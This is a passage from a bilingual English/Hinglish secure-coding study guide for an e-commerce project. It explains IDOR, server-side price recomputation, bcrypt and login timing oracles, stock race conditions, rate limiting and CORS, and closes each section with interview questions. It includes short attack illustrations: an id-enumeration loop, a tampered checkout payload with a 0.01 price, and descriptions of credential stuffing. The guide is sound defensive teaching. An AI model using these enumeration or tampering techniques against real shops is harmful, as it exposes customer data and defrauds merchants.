Every id in a URL is a number an attacker can change. A `for i in {1..100000}` loop over an endpoint
like this has dumped customer names, addresses, phone numbers and purchase histories out of more real
APIs than any other single bug class. **It requires no skill whatsoever**, which is exactly why it
keeps happening — and why a bored teenager with `curl` finds it before your pentester does.

**The fix is structural, not a code-review habit.** Put the ownership check **in the query**:

```sql
SELECT ... FROM orders WHERE id = ? AND user_id = ?
```

There is now **no path through this function that can return another user's row.** It is impossible to
forget the check later, because there is no version of the query without it. An
`if (order.userId !== requesterId) throw` *after* the fact would work too — but it can be deleted by
accident during a refactor, and a `WHERE` clause cannot be deleted by accident without the query
obviously changing meaning.

**404, not 403.** Telling an attacker "this order exists, but it is not yours" **confirms which ids are
real** — which is exactly the information they were probing for. Return 404 for "not yours" on any
resource whose *existence* is itself sensitive.

**Also: do not rely on unguessable ids as your access control.** A UUID makes enumeration harder, and
that is worth having (defence in depth) — but ids leak. They appear in URLs users paste into support
tickets, in `Referer` headers, in browser history, in analytics payloads, in shared screenshots.
"Unguessable" is obscurity; `WHERE user_id = ?` is security. Do both.

**This project.** `server/src/modules/orders/order.service.ts:316` (`getOrderById`) takes
`requesterId` and `requesterRole` as parameters *by design*, and `findOrderById` at `:330` puts
`AND o.user_id = ?` into the SQL. The doc comment at `:285-315` is this whole section. Note the details:
- Admins bypass the filter — **deliberately, explicitly, and only because the role came out of a signature-verified token the caller cannot forge** (`order.controller.ts:29` passes `user.role`, which came from `req.user`, which came from `jwt.verify`).
- `order.controller.ts:20` (`list`) — the orders list is scoped to `user.id` **by construction**: "there is no query parameter that could widen it."
- `order.controller.ts:12` (`create`) — "The buyer is the token holder. There is no `userId` in the checkout payload, so there is no way to place an order in someone else's name." Compare: an endpoint that accepted `{ userId }` in the body would let anyone order in anyone's name.
- `order.service.ts:48` — order *numbers* are random (`SS-20260713-A3F91C`), not sequential, "precisely so that knowing your own order number tells you nothing about anyone else's."

### 🇮🇳 हिंदी

**Concept.** IDOR — Insecure Direct Object Reference, ab officially **OWASP API #1: Broken Object
Level Authorization**. Duniya ki sabse zyada exploit ki jaane wali API bug.

Naive handler parameterised query bhi use karta hai aur authentication bhi maangta hai — phir bhi
breach hai:

```
GET /api/orders/1043      <- mera order. Theek.
GET /api/orders/1042      <- kisi aur ka order. Woh bhi theek, lagta hai.
```

**Caller authenticated *hai* — yahi jaal hai.** Uske paas bilkul valid token hai. Woh wahi hai jo woh
keh raha hai. Bug yeh hai ki humne **authentication** check kiya (aap kaun ho?) aur **authorization**
bhool gaye (kya aapko *yeh khaas object* dekhne ki ijaazat hai?).

URL ka har id ek number hai jise attacker badal sakta hai. Aise endpoint par `for i in {1..100000}`
wala loop kisi bhi doosri bug class se zyada asli APIs se customer ke naam, pate, phone number aur
purchase history baahar nikaal chuka hai. **Isme koi hunar nahi lagta** — isiliye yeh baar-baar hoti
hai.

**Fix structural hai, code-review ki aadat nahi.** Ownership check **query ke andar** daalo:
`WHERE id = ? AND user_id = ?`. Ab is function se doosre user ki row lautne ka **koi raasta bacha hi
nahi.** Baad mein bhool jaana namumkin hai, kyunki bina us clause ke query ka matlab hi badal jaayega.

**403 nahi, 404 do.** Attacker ko "yeh order hai to sahi, par tumhara nahi" batana **yeh confirm kar
deta hai ki kaunse id asli hain** — theek wahi jaankari jiske liye woh probe kar raha tha.

**Is project mein.** `order.service.ts:316` (`getOrderById` — `requesterId` aur `requesterRole` iske
parameters *jaan-boojhkar* hain), `:330` (`AND o.user_id = ?` SQL mein), `:285-315` (poora comment),
`order.controller.ts:12` ("buyer token holder hai; checkout payload mein `userId` hai hi nahi, to kisi
aur ke naam par order karna namumkin hai"), `order.service.ts:48` (order number random, sequential
nahi).

---

### Common mistake — checking auth but not ownership

```ts
// ❌ BREACH — authenticated, parameterised, and completely broken.
const order = await query('SELECT * FROM orders WHERE id = ?', [id]);

// ⚠️ BETTER, but deletable by an unlucky refactor:
const order = await query('SELECT * FROM orders WHERE id = ?', [id]);
if (order.user_id !== req.user.id) throw new AppError(404, 'NOT_FOUND', 'Order not found.');

// ✅ BEST — the check IS the query. There is no version of this that leaks.
const order = await query(
  'SELECT * FROM orders WHERE id = ? AND user_id = ?',
  [id, req.user.id],
);
// -> server/src/modules/orders/order.service.ts:330
```

---

### Interview questions — §9

**Basic — "What is IDOR?"**
> An authenticated user changes an id in a URL and reads or modifies an object they do not own, because the server checked *who they are* but not *what they may access*.

**Intermediate — "How do you prevent it?"**
> Put the ownership constraint in the query itself (`AND user_id = ?`), not in a post-hoc `if`. Return 404 rather than 403 so you do not confirm which ids exist. Never accept the owner's id from the request body — derive it from the verified token.

**Advanced — "Your admin can read any order. How do you keep that from becoming the bug?"**
> The bypass must be (a) explicit — a named `requesterRole` parameter, not an accidental `undefined` in a filter; (b) sourced from a signature-verified JWT claim, never from a header, query param, or request body the caller writes; and (c) narrow — admins bypass the *ownership* filter and nothing else. In `order.service.ts:321`, the bypass is literally `requesterRole === 'admin' ? undefined : requesterId`, and `undefined` means "no ownership filter" — a single, auditable expression that a reviewer can hold in their head. The failure mode to fear is the *implicit* bypass: a filter built from `req.query.userId` that an attacker can simply omit, so the "any user" path is the default rather than the exception.

---

## 10. Never trust the client: the server recomputes every price

### 🇬🇧 English

**Concept.** This is the rule that all the others are special cases of. State it once, cleanly:

> **The client tells you *intent* (what it wants).**
> **The server determines *facts* (what that costs, whether it is allowed, whether it is available).**
> **Any fact you accept from the client is a fact an attacker can choose.**

**The attack.** Suppose the checkout endpoint accepted this:

```json
POST /api/orders
{ "items": [{ "productId": 7, "quantity": 1, "price": 0.01 }],
  "subtotal": 0.01, "shipping": 0, "total": 0.01 }
```

Plenty of real shops have shipped exactly this. And there is **no browser in that request**. There is
no form validation to bypass, no `disabled` button to defeat, no React state to fight. It is a JSON
body, and JSON is written by whoever is holding the keyboard. *"But our frontend would never send
that"* is answered, completely, by `curl`.

**The client is not an untrusted-but-mostly-fine part of your system. It is the *least* trusted part,
because it runs entirely on the attacker's computer.** They can read your bundle (your admin routes
are *in* it), edit your JS at runtime, replay any request, and forge requests that never touched your
code at all.

**The fix.** The checkout payload carries **product ids and quantities, and nothing else** — the two
things only the client can know. Every number that touches money is looked up server-side, inside the
locked transaction, at the moment of purchase.

That is the strongest possible form of "not trusted": **there is nothing to validate, because we did
not accept it.** You cannot fail to validate a field that does not exist in your schema.

**The same rule kills the sibling attacks:**
- A **negative quantity** to generate a refund → schema: `min(1)`.
- An **absurd quantity** (`999999999`) as an inventory-denial attack (lock the stock, never pay) or an integer-overflow hazard in the totals → schema: `max(20)`.
- A **discount code the client marks as "applied"** → the server applies discounts, or nobody does.
- A **shipping cost of 0** asserted by the caller → the server computes shipping.
- A **`userId` in the body** → the buyer is the token holder, full stop.
- A **`role: "admin"`** field on a profile update → mass assignment; the update whitelist rejects it.

**This project.**
- `server/src/modules/orders/order.schema.ts:23` — `checkoutSchema` accepts `items: [{ productId, quantity }]` and `shippingAddress`. **No price. No subtotal. No total.** The comment: *"Accepting a `price` here would be accepting the customer's opinion of what they owe you."*
- `order.schema.ts:30` — `quantity: z.number().int().min(1).max(20)`, with the reasoning for the upper bound spelled out.
- `server/src/modules/orders/order.service.ts:180` — `unitPrice: Number(product.price)` — **THE price: read from the database, under lock, right now.**
- `order.service.ts:203` — `calculateTotals(lines)` recomputes subtotal, shipping, tax and total server-side, from the values it just read.
- `order.service.ts:234` — the prices are then **snapshotted** onto `order_items`, so if the product is repriced tomorrow, the receipt does not change.
- The frontend says the same thing at the call site: `src/features/checkout/pages/CheckoutPage.tsx` (`placeOrder`) — *"the numbers we rendered in `OrderSummary` were a UX affordance; the numbers on the order are the server's."*

### 🇮🇳 हिंदी

**Concept.** Yeh woh rule hai jiske baaki sab special case hain. Ek baar saaf-saaf:

> **Client aapko *iraada* batata hai (usko kya chahiye).**
> **Server *sach* tay karta hai (uski keemat kya hai, ijaazat hai ya nahi, stock hai ya nahi).**
> **Client se maana gaya har "sach" woh sach hai jo attacker khud chun sakta hai.**

**Attack.** Maan lijiye checkout endpoint yeh accept karta:

```json
{ "items": [{ "productId": 7, "quantity": 1, "price": 0.01 }], "total": 0.01 }
```

Bahut saari asli shops ne bilkul yahi ship kiya hai. Aur **us request mein browser hai hi nahi**. Na
form validation bypass karni hai, na `disabled` button ko harana hai, na React state se ladna hai. Woh
sirf ek JSON body hai, aur JSON wahi likhta hai jiske haath mein keyboard hai. *"Par hamara frontend
aisa kabhi nahi bhejega"* ka poora jawab hai: `curl`.

**Client aapke system ka "thoda kam bharosemand" hissa nahi hai. Woh sabse kam bharosemand hissa hai,
kyunki woh poora ka poora attacker ke computer par chalta hai.**

**Fix.** Checkout payload mein **sirf product ids aur quantities** hain — wahi do cheezein jo sirf
client jaanta hai. Paise ko chhoone wala har number server par, locked transaction ke andar, kharidne
ke us pal par dekha jaata hai.

Yeh "trust nahi karna" ka sabse taakatwar roop hai: **validate karne ko kuch hai hi nahi, kyunki humne
usko liya hi nahi.** Jo field aapke schema mein hai hi nahi, uski validation bhool hi nahi sakte.

**Is project mein.** `order.schema.ts:23` (**na price, na subtotal, na total**), `:30`
(`quantity` par `min(1).max(20)`), `order.service.ts:180` (**THE price: DB se, lock ke andar, abhi**),
`:203` (`calculateTotals` server par), `:234` (prices `order_items` par snapshot).

---

### Interview questions — §10

**Basic — "The client sends the total. Is that a problem?"**
> Yes. It is the price the *buyer* chose. The server must recompute every number that touches money from its own database.

**Intermediate — "We validate the price in the browser before sending it. Isn't that enough?"**
> No. Browser validation is a UX feature — it tells honest users about a mistake quickly. It is not a control, because the attacker does not use your browser. They `curl` the endpoint, or delete your validation function in devtools. Every client-side check is a *duplicate* of a server-side check; if it exists only on the client, it does not exist.

**Advanced — "What is the strongest way to express 'do not trust the client price'?"**
> Do not have a `price` field in your schema at all. A field you never accept is a field you can never forget to validate — validation you have to *remember* to do is validation that eventually gets forgotten in a refactor. `order.schema.ts:23` accepts `{ productId, quantity }` and nothing else; the server reads the price under lock and snapshots it onto the order row. There is no code path in which a client-supplied number reaches the ledger.

---

## 11. Passwords: bcrypt, salt, cost factor, and the login oracle

### 🇬🇧 English

**Hashing is not encryption, and the difference is the whole point.**

- **Encryption is reversible by design.** It has a key. If *you* can decrypt, so can anyone who steals
  the key — which lives on the same machine as the data it protects.
- **Hashing is one-way.** We never need the plaintext password back; we only need to answer *"is this
  the same string?"* A one-way function answers exactly that and nothing more, so a full database dump
  **yields no passwords**.

A corollary worth knowing: this is why we **cannot email you your password** — and why any site that
*can* is a site you should not use.

**Why not a fast hash (SHA-256, MD5)?** **Speed is the vulnerability.** A modern GPU computes
*billions* of SHA-256 hashes per second. A leaked table of SHA-256 passwords is cracked — for every
user with a human-plausible password — in hours. Password hashing must be **deliberately slow**.

**Salt.** A random value, unique per user, mixed into the hash. It means:
- Two users with the same password get **different hashes** — so an attacker cannot see that 40,000
  users share a password and crack them all at once.
- A precomputed **rainbow table** is useless: it would have to be recomputed for every distinct salt.

bcrypt salts **automatically** and stores the salt inside its own 60-character output. You do not
manage it, and you should not try to.

**The cost factor — and why it must rise over time.** This is the one parameter that lets a hash from
2015 stay expensive in 2026. bcrypt at cost 12 does 2^12 = 4096 iterations of its internal key
schedule: about 250ms on current server hardware.

**Each +1 doubles the work — for the attacker, and for you.**

- 250ms is invisible to a user who logs in once.
- For an attacker with a stolen dump, it means **~4 guesses per second per core** instead of ~4
  *billion*. A weekend of cracking becomes millennia.
- Set it too high and `/login` becomes **your own DoS vector** — which is why the rate limiter exists.
- Set it too low and the dump is cheap to crack.

**Revisit it as hardware improves. That is the entire point of it being tunable.** (Modern alternative:
**argon2id**, which is memory-hard as well as slow, and therefore much harder to accelerate on a GPU or
ASIC. If you are choosing today, choose argon2id. bcrypt remains perfectly respectable and is used
here.)

**THE LOGIN ORACLE — and the two channels that leak it.** This is the detail that separates a thorough
answer from a checklist one.

**Channel 1 — the response.** If an unknown email returned *"no account with that email"* and a wrong
password returned *"incorrect password"*, then `/login` is a **free membership oracle**. An attacker
feeds it a breach dump and learns exactly which of those 10 million addresses have accounts here. That
list is worth money on its own — targeted phishing ("we noticed unusual activity on your ShopSphere
account") — and it **halves the work of credential stuffing.** So both cases must return the
**identical** message and status: `401 — "Incorrect email or password."`

**Channel 2 — the clock. This is the one nobody mentions, and it is the whole reason for the dummy
hash.** If we returned early on an unknown email, that path would skip bcrypt entirely and answer in
~2ms, while a known email with a wrong password would take ~250ms. **The response text says nothing,
but the *timing* says everything** — and it is trivially measurable over a network with a hundred
samples.

So the unknown-email path deliberately performs a bcrypt comparison against a **throwaway hash**: same
work, same latency, no signal. The result is discarded. It is pure timing ballast.

```ts
// server/src/modules/auth/auth.service.ts:52
const DUMMY_HASH = bcrypt.hashSync('timing-equalisation-placeholder', BCRYPT_COST);

// server/src/modules/auth/auth.service.ts:156
// If `row` is undefined we STILL run bcrypt — against the dummy — so the unknown-email
// path costs exactly as much as the wrong-password path. Same text, same status, same clock.
const passwordMatches = await bcrypt.compare(input.password, row?.password_hash ?? DUMMY_HASH);
if (!row || !passwordMatches) {
  throw new AppError(401, 'UNAUTHENTICATED', 'Incorrect email or password.');
}
```

**The 72-byte trap.** `bcrypt` silently **truncates its input at 72 bytes**. Allow a longer password
and two different passwords sharing a 72-byte prefix produce the **same hash** — a genuine,
shipped-in-production vulnerability class. This project caps the password at 72 in the schema
(`src/features/auth/schema/authSchema.ts:46`) and says why, right there.

**Password policy — the modern, correct one.** NIST 800-63B: **length buys entropy; composition rules
do not.** Aggressive rules ("one uppercase, one symbol, no repeats") measurably push users toward
`Password1!` and sticky notes. The genuinely useful check — *is this password in a breach corpus?* —
can only happen server-side (Have I Been Pwned's k-anonymity API). This project uses a low, honest bar
(8+ chars, a letter, a number — `authSchema.ts:43-51`) and is explicit that the strength meter
(`authSchema.ts:113`) is **a nudge, not a security control**: "`P@ssw0rd!` scores 4 out of 4 here and
is in every breach list ever compiled."

**This project.** `server/src/modules/auth/auth.service.ts:46` (`BCRYPT_COST = 12`, with the full
reasoning above it at `:17-45`), `:52` (`DUMMY_HASH`), `:95` (`bcrypt.hash` on register),
`:127-163` (`login`, with the enumeration comment at `:138-155`), `:291` (`logout` **revokes the token
server-side**, not just clearing the cookie — "logout that only clears client state is not logout").

**One honest disclosure the code makes about itself:** `register` (`:94`) *does* reveal whether an
email is already registered — it returns 409 on the UNIQUE index violation. That is a real enumeration
leak, and the comment says so. The airtight fix is to always return 202 and send a "you already have an
account" email instead — a UX cost most consumer sites decline to pay. **Login, where it matters most,
leaks nothing.** Knowing where your own trade-offs are is worth more in an interview than pretending
you have none.

### 🇮🇳 हिंदी

**Hashing encryption nahi hai, aur yahi poora point hai.**

- **Encryption jaan-boojhkar wapas ulta ho sakta hai.** Usme key hoti hai. Agar *aap* decrypt kar sakte
  ho, to woh bhi kar sakta hai jisne key chura li — aur key usi machine par rehti hai jahan data hai.
- **Hashing ek-tarfa hai.** Humein plaintext password wapas chahiye hi nahi; sirf itna poochhna hai
  *"kya yeh wahi string hai?"* One-way function bilkul yahi jawab deta hai aur kuch nahi — to poora
  database dump bhi **koi password nahi deta**.

Isi ka nateeja: hum aapko aapka password email nahi kar sakte — aur jo site kar sakti hai, us site ka
istemaal nahi karna chahiye.

**Fast hash (SHA-256, MD5) kyun nahi?** **Speed hi kamzori hai.** Aaj ka GPU ek second mein *arbon*
SHA-256 hashes nikal deta hai. SHA-256 wala leaked table ghanton mein crack ho jaata hai. Password
hashing **jaan-boojhkar dheemi** honi chahiye.

**Salt.** Har user ke liye alag random value, hash mein mila di jaati hai. Matlab: ek jaisa password
rakhne wale do users ke **hash alag** honge, aur precomputed **rainbow table** bekaar ho jaayegi.
bcrypt salt **apne aap** lagata hai aur usko apne 60-character output ke andar hi rakh leta hai.

**Cost factor — aur woh time ke saath badhna kyun chahiye.** Yahi ek parameter hai jo 2015 ke hash ko
2026 mein bhi mehnga rakhta hai. bcrypt cost 12 = 2^12 = 4096 iterations ≈ 250ms.

**Har +1 kaam ko dugna kar deta hai — attacker ke liye bhi, aapke liye bhi.** 250ms us user ko dikhta
hi nahi jo ek baar login karta hai. Par chura hua dump lekar baithe attacker ke liye iska matlab hai
**~4 guess prati second prati core**, na ki ~4 *arab*. Weekend ka crack hazaaron saal ban jaata hai.
Zyada bada kar do to `/login` khud aapka **DoS vector** ban jaata hai (isiliye rate limiter hai). Kam
rakh do to dump sasta crack ho jaata hai. **Hardware behtar hote hi isko badhao — tunable hone ka
matlab hi yahi hai.**

**LOGIN ORACLE — aur woh do channels jo isko leak karte hain.**

**Channel 1 — response.** Agar unknown email par "is email ka account nahi hai" aur galat password par
"password galat hai" aata, to `/login` ek **muft membership oracle** ban jaata. Attacker breach dump
daal deta hai aur pata kar leta hai ki un 1 crore addresses mein se kiska account yahan hai. Woh list
khud paise ki hai (targeted phishing) aur credential stuffing ka aadha kaam bacha deti hai. Isliye
dono case mein **bilkul ek jaisa** message aur status: `401 — "Incorrect email or password."`

**Channel 2 — ghadi. Yeh koi nahi bolta, aur dummy hash ki poori wajah yahi hai.** Agar unknown email
par hum jaldi return kar dete, to woh raasta bcrypt chhodkar ~2ms mein jawab deta, jabki known email +
galat password ~250ms leta. **Response ka text kuch nahi bolta, par *timing* sab bol deti hai** — aur
sau samples se network par usko naapna bilkul aasaan hai. Isliye unknown-email wala raasta ek
**bekaar hash** ke khilaaf bcrypt chalata hai: wahi kaam, wahi der, koi signal nahi.

**72-byte jaal.** `bcrypt` apna input **72 bytes par chupchaap kaat deta hai**. Isse lamba password
allow karoge to ek jaisi 72-byte shuruaat wale do alag passwords ka **hash ek hi** ho jaayega — asli,
production mein ship ho chuki vulnerability. Isliye schema mein cap hai
(`src/features/auth/schema/authSchema.ts:46`).

**Is project mein.** `auth.service.ts:46` (`BCRYPT_COST = 12`), `:52` (`DUMMY_HASH`),
`:127-163` (`login` + enumeration comment), `:291` (`logout` server par token **revoke** karta hai,
sirf cookie clear nahi — "jo logout sirf client state saaf karta hai woh logout hai hi nahi").

---

### Interview questions — §11

**Basic — "How do you store passwords?"**
> bcrypt (or argon2id) with a per-user salt and a tuned cost factor. Never encryption, never a fast hash, never plaintext.

**Intermediate — "Why is bcrypt slow on purpose, and what is the cost factor?"**
> Because a fast hash is a fast *crack*. The cost factor sets the iteration count exponentially: each +1 doubles the work. 12 (~250ms) is invisible to a user logging in once but reduces an offline attacker from billions of guesses per second to a handful. It must be raised as hardware improves — that is why it is a parameter and not a constant.

**Advanced — "Your login says 'incorrect email or password' for both cases. Is user enumeration fixed?"**
> Not necessarily — you have closed the *response* channel and left the *timing* channel wide open. If the unknown-email branch returns early, it skips bcrypt and answers in ~2ms while the wrong-password branch takes ~250ms. Anyone can measure that. The fix is to do the same work either way: hash the supplied password against a dummy hash when no user is found (`auth.service.ts:156`) and discard the result. And then check your other endpoints — registration (409 on duplicate), password reset ("we sent you an email" vs "no such user"), and even a rate limiter that only counts *existing* users will all leak the same fact. Enumeration is a property of the whole system, not one handler.

---

## 12. Race conditions: two shoppers, one unit of stock

### 🇬🇧 English

**Concept.** Two customers click "Buy" on the last unit within the same few milliseconds. Consider the
intuitive implementation, with no transaction and no locking:

```
A: SELECT stock FROM products WHERE id = 7    -> 1     "great, it's in stock"
B: SELECT stock FROM products WHERE id = 7    -> 1     "great, it's in stock"
A: UPDATE products SET stock = 0 WHERE id = 7           (1 - 1)
B: UPDATE products SET stock = 0 WHERE id = 7           (1 - 1, again)
A: INSERT order ...                                     both orders confirmed
B: INSERT order ...
```

**Both customers have been charged for the last unit.** One of them is getting an apology email.

This is a **TOCTOU** bug — Time Of Check To Time Of Use — and it is **not rare or theoretical**. It is
*guaranteed* to happen the moment two people click Buy on a low-stock item within the same few
milliseconds, which on any flash sale is **continuously**.

**And you cannot fix it by checking harder.** Check again just before the write? There is still a gap
between the second check and the write, and that gap is exactly where the other transaction lives. The
gap cannot be closed by more checking; it can only be closed by **not letting the other transaction
look.**

**`SELECT ... FOR UPDATE` closes the gap** by taking an **exclusive row lock**:

```
A: BEGIN; SELECT stock ... FOR UPDATE  -> 1, row 7 now LOCKED by A
B: BEGIN; SELECT stock ... FOR UPDATE  -> *** BLOCKS ***, waiting for A
A: stock >= 1, UPDATE stock = 0, INSERT order, COMMIT; lock released
B: ...unblocks, and now reads stock = 0  -> 409 OUT_OF_STOCK. Correct.
```

The read and the write become **one indivisible unit**. B cannot observe the world between A's check
and A's decrement, **because B is not allowed to look until A has finished.**

**A plain `SELECT` would not do this.** Under InnoDB's default REPEATABLE READ isolation, a plain
`SELECT` is a **non-locking snapshot read** — it would happily hand B the stale value `1` while A was
mid-flight. **`FOR UPDATE` is the entire point**; without it, the transaction gives you atomicity but
not the *isolation* this needs. (This is a genuinely good thing to be able to say: a transaction is
not automatically a lock.)

**Two supporting details that turn a correct answer into a senior one:**

1. **Lock rows in a deterministic order.** Two orders containing the same two products in opposite
   orders would each hold the lock the other needs — a **deadlock**, and MySQL kills one of them with
   an error. Sorting the ids before locking is the standard, cheap prevention.
   (`order.service.ts:136` — `const productIds = [...requested.keys()].sort((a, b) => a - b);`)

2. **Everything is one transaction.** The locks, the stock decrements, the order row, the line items.
   If line 4 is short of stock, lines 1–3 must not silently stay decremented. The rollback restores the
   world exactly, and the customer gets **one clean 409 naming the product that was short**. Partial
   checkouts are what make inventory drift away from reality until someone does a manual audit.

**The defence-in-depth layers.** The `UPDATE` carries its own guard —
`UPDATE products SET stock = stock - ? WHERE id = ? AND stock >= ?` (`order.service.ts:194`). Strictly
redundant while we hold the row lock, but it costs nothing, and if someone later refactors the
`FOR UPDATE` away, the `UPDATE` affects **0 rows** instead of writing a negative stock. And the `stock`
column is `UNSIGNED`, so a negative would error out at the schema level. Three layers of the same
guarantee, cheaply.

**The alternative — optimistic locking.** Instead of a lock, add a `version` column:
`UPDATE products SET stock = stock - 1, version = version + 1 WHERE id = ? AND version = ?`. If
`affectedRows === 0`, someone else got there first; re-read and retry. Better under **low contention**
(no lock waiting, no deadlocks). Worse under **high contention** (everyone retries in a storm). For a
flash sale on one SKU — the highest-contention case there is — pessimistic locking is the right call.

**This project.** `server/src/modules/orders/order.service.ts:127` (`checkout`), with the full
walkthrough at `:53-126`. `:138` (`withTransaction`), `:141-149` (the `SELECT ... FOR UPDATE`),
`:136` (deterministic lock order), `:130-133` (duplicate cart lines merged first — "a cart that lists
product 7 twice must lock and decrement once, or the FOR UPDATE ordering guarantee is meaningless"),
`:192-201` (guarded decrement). Also `auth.service.ts:207` uses the same `FOR UPDATE` on the refresh
token row, for the same reason: two tabs refreshing simultaneously would otherwise both rotate the same
token and one would look like reuse.

### 🇮🇳 हिंदी

**Concept.** Do customers aakhri unit par ek hi pal mein "Buy" dabate hain. Bina transaction aur bina
lock wali seedhi implementation mein:

```
A: SELECT stock -> 1   "stock hai"
B: SELECT stock -> 1   "stock hai"
A: UPDATE stock = 0
B: UPDATE stock = 0    (dobara)
A: INSERT order        dono orders confirm
B: INSERT order
```

**Dono customers se aakhri unit ka paisa le liya gaya.** Ek ko maafi wala email jaayega.

Yeh **TOCTOU** bug hai — Time Of Check To Time Of Use — aur **na yeh durlabh hai na kaalpanik**. Jaise
hi do log low-stock item par kuch milliseconds ke andar Buy dabate hain, yeh **pakka** hota hai — aur
flash sale mein yeh **lagataar** hota rehta hai.

**Aur isko "aur achhe se check karke" theek nahi kar sakte.** Write se theek pehle dobara check karoge?
Doosre check aur write ke beech phir bhi ek gap hai, aur usi gap mein doosri transaction rehti hai. Gap
zyada checking se band nahi hota; woh sirf **doosri transaction ko dekhne hi na dene** se band hota
hai.

**`SELECT ... FOR UPDATE` gap band karta hai** — exclusive row lock lekar. B ko A ke check aur A ke
decrement ke beech ki duniya dikhti hi nahi, **kyunki A ke khatam hone tak B ko dekhne hi nahi diya
jaata.**

**Simple `SELECT` yeh nahi karta.** InnoDB ki default REPEATABLE READ mein simple `SELECT` ek
**non-locking snapshot read** hai — woh B ko purana `1` khushi-khushi de dega jabki A beech mein hai.
**`FOR UPDATE` hi asli baat hai**; uske bina transaction aapko atomicity deti hai, par woh *isolation*
nahi jo yahan chahiye. (Yeh bolna sach mein achha hai: transaction apne aap lock nahi hai.)

**Do aur baatein jo jawab ko senior bana deti hain:**

1. **Rows ko ek tay order mein lock karo.** Do orders jinme wahi do products ulte kram mein hain, dono
   ek-doosre ka lock pakde reh jaayenge — **deadlock**, aur MySQL ek ko maar deta hai. Lock se pehle
   ids sort kar dena sasta aur standard bachaav hai. (`order.service.ts:136`)
2. **Sab kuch ek hi transaction mein.** Agar chauthi line ka stock kam pada, to pehli teen ka stock
   chupchaap kata nahi rehna chahiye. Rollback duniya wapas theek kar deta hai, aur customer ko **ek
   saaf 409 milta hai jisme us product ka naam hai** jiska stock kam tha.

**Is project mein.** `order.service.ts:127` (`checkout`, poora explanation `:53-126`), `:141-149`
(`SELECT ... FOR UPDATE`), `:136` (lock order), `:192-201` (guarded decrement). `auth.service.ts:207`
par bhi wahi `FOR UPDATE`, usi wajah se.

---

### Interview questions — §12

**Basic — "What is a race condition?"**
> Two operations interleave in a way that produces a result neither would alone. In a shop: two checkouts read the same stock count and both decrement it, overselling the item.

**Intermediate — "How do you prevent overselling?"**
> Do the check and the write inside one transaction, with `SELECT ... FOR UPDATE` on the stock row so the second transaction blocks until the first commits. A transaction alone is not enough — a plain `SELECT` under REPEATABLE READ is a non-locking snapshot read and will return the stale value.

**Advanced — "Where does that design deadlock, and how do you avoid it?"**
> Two concurrent orders locking the same rows in opposite orders: order 1 locks product 3 then wants 7; order 2 locks 7 then wants 3. Each holds what the other needs. MySQL detects it and kills one with `ER_LOCK_DEADLOCK`. The fix is a **deterministic lock order** — sort the ids before locking, so every transaction acquires the same rows in the same sequence and a cycle is impossible (`order.service.ts:136`). Two further points worth volunteering: merge duplicate cart lines *before* sorting, or the ordering guarantee is meaningless (`:130`); and keep transactions short — a lock held across a network call to a payment provider will turn a correctness fix into an availability outage.

---

## 13. Rate limiting, helmet, CORS

### 🇬🇧 English

#### Rate limiting

**Why.** Login is the one endpoint where an attacker gets **unlimited free guesses at a secret**.
bcrypt makes each guess expensive *for them* — but that arithmetic only works if they cannot run
millions of them. A credential-stuffing bot with a leaked password list will happily try 10,000
email/password pairs a minute against an unthrottled endpoint. **Rate limiting is what converts
"expensive per guess" into "infeasible in aggregate."**

**And it is self-defence.** bcrypt at cost 12 burns ~250ms of CPU **per attempt**. An unthrottled
`/login` is therefore a trivially cheap **CPU-exhaustion DoS against your own server**: an attacker
needs no botnet, just a loop.

**This project.** `server/src/middleware/rateLimit.ts:25` — `authLimiter`: 20 requests / 15 min on
`/api/auth`, with `skipSuccessfulRequests: true` ("otherwise a busy office behind one NAT'd IP locks
itself out by simply working"). `:44` — `apiLimiter`: 300/min on everything else, "a blunt ceiling to
stop a runaway script or a scraper from saturating the connection pool — not to stop a determined
attacker, who has more than one IP." `server/src/app.ts:111-112` mounts them **before** the routers, so
a flood is rejected **before** it reaches the database or bcrypt.

**The one that catches people:** `app.set('trust proxy', 1)` (`server/src/app.ts:46`). Behind a reverse
proxy, the socket's remote address is the *proxy's*, so without this the limiter sees the entire
internet as **one IP** and rate-limits everyone as a single client. But note the `1`: trust exactly one
hop. Trusting **all** proxies would let a client spoof `X-Forwarded-For` and dodge the limiter
entirely — a "fix" that is worse than the bug.

#### Helmet

A set of secure-by-default response headers: `Content-Security-Policy`, `X-Content-Type-Options:
nosniff`, `X-Frame-Options` / `frame-ancestors` (clickjacking), `Strict-Transport-Security`,
`Referrer-Policy`, and removal of `X-Powered-By`. One line, meaningful defence in depth.
`server/src/app.ts:51`. Also `app.disable('x-powered-by')` at `:48` — do not advertise the framework;
that is free reconnaissance for anyone scanning for known CVEs.

#### CORS — what it actually is

**CORS is a BROWSER restriction, not a server one. This is the sentence to lead with.**

The Same-Origin Policy is a rule **the browser enforces on the JavaScript it is running**: script from
origin A may not *read* a response from origin B. CORS is the mechanism by which origin B says
*"actually, A may read my responses."*

Three consequences people get wrong:

1. **CORS does not protect your server.** `curl` has no same-origin policy. Postman has no same-origin
   policy. A Python script has no same-origin policy. **CORS restricts browsers, and only browsers.**
   If your API is protected only by CORS, it is not protected.
2. **CORS is not CSRF protection.** The forged request is still **sent**, and the cookies are still
   **attached**. CORS only governs whether the attacker's JS may **read the response** — and a CSRF that
   places an order does not care about the response. (See §7.)
3. **A preflight is not always sent.** "Simple" requests (GET, or a POST with
   `application/x-www-form-urlencoded` / `multipart/form-data` / `text/plain` and no custom headers) go
   straight out with **no `OPTIONS` first**. This is exactly why an HTML `<form>` can CSRF you and a
   `fetch()` with `Content-Type: application/json` cannot — the JSON content type forces a preflight,
   and the browser will not send the real request if the preflight is refused.

**`Access-Control-Allow-Origin: *` with credentials is FORBIDDEN by the spec.** Not discouraged —
forbidden; the browser will refuse the response. And the reason is exactly the design lesson: a
wildcard + credentials would mean **every website on the internet** could make authenticated requests
to your API using your users' cookies and read the answers. The spec makes the dangerous config
*impossible* rather than merely inadvisable. So `credentials: true` **requires** an explicit, exact
origin.

**This project.** `server/src/app.ts:67-72`:

```ts
app.use(cors({
  origin: env.CLIENT_ORIGIN,   // an explicit origin, from the environment, per deployment
  credentials: true,           // mandatory for the refresh cookie to cross origins
}));
```

The comment says why both lines are what they are. And in **development**, `vite.config.ts:20-28`
proxies `/api` through Vite so the browser sees a **same-origin** request — no CORS in the loop at all,
and no cross-site cookie restrictions on the refresh cookie.

### 🇮🇳 हिंदी

#### Rate limiting

Login hi woh ek endpoint hai jahan attacker ko kisi secret par **anginat muft guesses** milte hain.
bcrypt har guess ko *uske liye* mehnga banata hai — par yeh ganit tabhi chalta hai jab woh laakhon
